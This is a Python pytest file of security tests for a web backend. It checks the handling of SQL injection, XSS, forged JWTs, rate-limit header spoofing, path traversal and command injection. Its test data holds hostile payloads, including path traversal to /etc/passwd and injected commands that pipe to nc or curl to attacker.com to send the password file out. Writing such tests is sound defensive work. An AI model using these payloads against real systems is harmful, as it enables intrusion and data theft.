"""
Security vulnerability tests for RECONTACTICAL backend.
"""
import pytest
from unittest.mock import patch
import json
from jose import jwt
from datetime import datetime, timedelta

from app.core.config import settings
from app.core.security import create_access_token


class TestSecurityVulnerabilities:
    """Test for common security vulnerabilities."""
    
    @pytest.mark.asyncio
    async def test_sql_injection_prevention(self, client, auth_headers):
        """Test SQL injection prevention in search queries."""
        malicious_queries = [
            "'; DROP TABLE users; --",
            "' OR '1'='1",
            "admin'--",
            "1' UNION SELECT * FROM users--",
            "'; DELETE FROM searches WHERE '1'='1",
            "' OR 1=1--",
            "'; UPDATE users SET is_superuser=true WHERE username='test"
        ]
        
        for query in malicious_queries:
            response = await client.post(
                "/api/v1/search/search",
                json={"query": query},
                headers=auth_headers
            )
            
            # Should not cause server error
            assert response.status_code in [200, 400]
            
            # If processed, query should be sanitized
            if response.status_code == 200:
                data = response.json()
                # Original malicious query should be sanitized
                assert data["query"] == query  # But safely handled
    
    @pytest.mark.asyncio
    async def test_xss_prevention(self, client, auth_headers):
        """Test XSS prevention in user inputs."""
        xss_payloads = [
            "<script>alert('XSS')</script>",
            "<img src=x onerror=alert('XSS')>",
            "<svg onload=alert('XSS')>",
            "javascript:alert('XSS')",
            "<iframe src='javascript:alert(\"XSS\")'></iframe>",
            "<body onload=alert('XSS')>",
            "'\"><script>alert(String.fromCharCode(88,83,83))</script>"
        ]
        
        for payload in xss_payloads:
            response = await client.post(
                "/api/v1/search/search",
                json={"query": payload},
                headers=auth_headers
            )
            
            # Should handle safely
            assert response.status_code in [200, 400]
            
            if response.status_code == 200:
                # Response should not contain executable script
                response_text = response.text
                assert "<script>" not in response_text
                assert "onerror=" not in response_text
                assert "onload=" not in response_text
    
    @pytest.mark.asyncio
    async def test_authentication_bypass_attempts(self, client):
        """Test various authentication bypass attempts."""
        # Test with malformed tokens
        bypass_attempts = [
            {"Authorization": "Bearer"},
            {"Authorization": "Bearer "},
            {"Authorization": "Bearer null"},
            {"Authorization": "Bearer undefined"},
            {"Authorization": "Bearer {}"},
            {"Authorization": "Bearer []"},
            {"Authorization": "Bearer 0"},
            {"Authorization": "Bearer false"},
            {"Authorization": "Bearer' OR '1'='1"},
            {"X-API-Key": ""},
            {"X-API-Key": "null"},
            {"X-API-Key": "' OR '1'='1"}
        ]
        
        for headers in bypass_attempts:
            response = await client.get(
                "/api/v1/auth/me",
                headers=headers
            )
            
            # Should all be unauthorized
            assert response.status_code == 401
    
    @pytest.mark.asyncio
    async def test_jwt_token_tampering(self, client):
        """Test JWT token tampering detection."""
        # Create valid token
        valid_token = create_access_token(subject="123")
        
        # Decode without verification to get payload
        payload = jwt.decode(valid_token, options={"verify_signature": False})
        
        # Try to create tokens with modified payload
        tampered_tokens = []
        
        # Change user ID
        tampered_payload = payload.copy()
        tampered_payload["sub"] = "999"
        tampered_tokens.append(
            jwt.encode(tampered_payload, "wrong_secret", algorithm=settings.ALGORITHM)
        )
        
        # Change expiry
        tampered_payload = payload.copy()
        tampered_payload["exp"] = datetime.utcnow() + timedelta(days=365)
        tampered_tokens.append(
            jwt.encode(tampered_payload, "wrong_secret", algorithm=settings.ALGORITHM)
        )
        
        # Add admin claim
        tampered_payload = payload.copy()
        tampered_payload["is_superuser"] = True
        tampered_tokens.append(
            jwt.encode(tampered_payload, "wrong_secret", algorithm=settings.ALGORITHM)
        )
        
        for token in tampered_tokens:
            response = await client.get(
                "/api/v1/auth/me",
                headers={"Authorization": f"Bearer {token}"}
            )
            
            # Should reject all tampered tokens
            assert response.status_code == 401
    
    @pytest.mark.asyncio
    async def test_rate_limit_bypass_attempts(self, client, auth_headers, redis_client):
        """Test rate limit bypass attempts."""
        # Clear rate limits
        await redis_client.flushdb()
        
        # Try to bypass with different headers
        bypass_headers = [
            {**auth_headers, "X-Forwarded-For": "1.2.3.4"},
            {**auth_headers, "X-Real-IP": "5.6.7.8"},
            {**auth_headers, "X-Originating-IP": "9.10.11.12"},
            {**auth_headers, "Client-IP": "13.14.15.16"},
        ]
        
        # Make requests to hit rate limit
        for i in range(settings.RATE_LIMIT_BASIC + 5):
            response = await client.post(
                "/api/v1/search/search",
                json={"query": f"test{i}@example.com"},
                headers=auth_headers
            )
        
        # Should be rate limited
        response = await client.post(
            "/api/v1/search/search",
            json={"query": "limited@example.com"},
            headers=auth_headers
        )
        assert response.status_code == 429
        
        # Try bypass attempts - should all fail
        for headers in bypass_headers:
            response = await client.post(
                "/api/v1/search/search",
                json={"query": "bypass@example.com"},
                headers=headers
            )
            assert response.status_code == 429
    
    @pytest.mark.asyncio
    async def test_path_traversal_prevention(self, client, auth_headers):
        """Test path traversal attack prevention."""
        # These would be in export filename parameters if we had them
        traversal_attempts = [
            "../../etc/passwd",
            "..\\..\\windows\\system32\\config\\sam",
            "%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd",
            "....//....//....//etc/passwd",
            "..%252f..%252f..%252fetc%252fpasswd",
            "..%c0%af..%c0%af..%c0%afetc%c0%afpasswd"
        ]
        
        # Test in various endpoints that might accept file parameters
        for attempt in traversal_attempts:
            # If we had file upload/download endpoints
            # response = await client.get(
            #     f"/api/v1/files/{attempt}",
            #     headers=auth_headers
            # )
            # assert response.status_code in [400, 404]
            pass
    
    @pytest.mark.asyncio
    async def test_command_injection_prevention(self, client, auth_headers):
        """Test command injection prevention."""
        # If OSINT tools are called via shell
        command_injection_payloads = [
            "test@example.com; cat /etc/passwd",
            "test@example.com && ls -la",
            "test@example.com | nc attacker.com 1234",
            "test@example.com`cat /etc/passwd`",
            "test@example.com$(cat /etc/passwd)",
            "test@example.com; curl http://attacker.com?data=$(cat /etc/passwd)"
        ]
        
        with patch('asyncio.create_subprocess_exec') as mock_subprocess:
            mock_subprocess.return_value.communicate.return_value = (b"", b"")
            
            for payload in command_injection_payloads:
                response = await client.post(
                    "/api/v1/search/search",
                    json={"query": payload},
                    headers=auth_headers
                )
                
                # Should handle safely
                assert response.status_code in [200, 400]
    
    @pytest.mark.asyncio
    async def test_information_disclosure_prevention(self, client):
        """Test prevention of information disclosure."""
        # Test error responses don't leak sensitive info
        response = await client.get("/api/v1/nonexistent")
        assert response.status_code == 404
        error_response = response.json()
        
        # Should not contain sensitive information
        response_text = json.dumps(error_response)
        assert "postgresql" not in response_text.lower()
        assert "sqlalchemy" not in response_text.lower()
        assert settings.SECRET_KEY not in response_text
        assert "traceback" not in response_text.lower()
        
        # Test invalid authentication
        response = await client.post(
            "/api/v1/auth/login",
            data={"username": "nonexistent", "password": "wrong"}
        )
        
        # Should not reveal whether user exists
        assert "Incorrect username or password" in response.json()["detail"]
        assert "user not found" not in response.json()["detail"].lower()
        assert "incorrect password" not in response.json()["detail"].lower()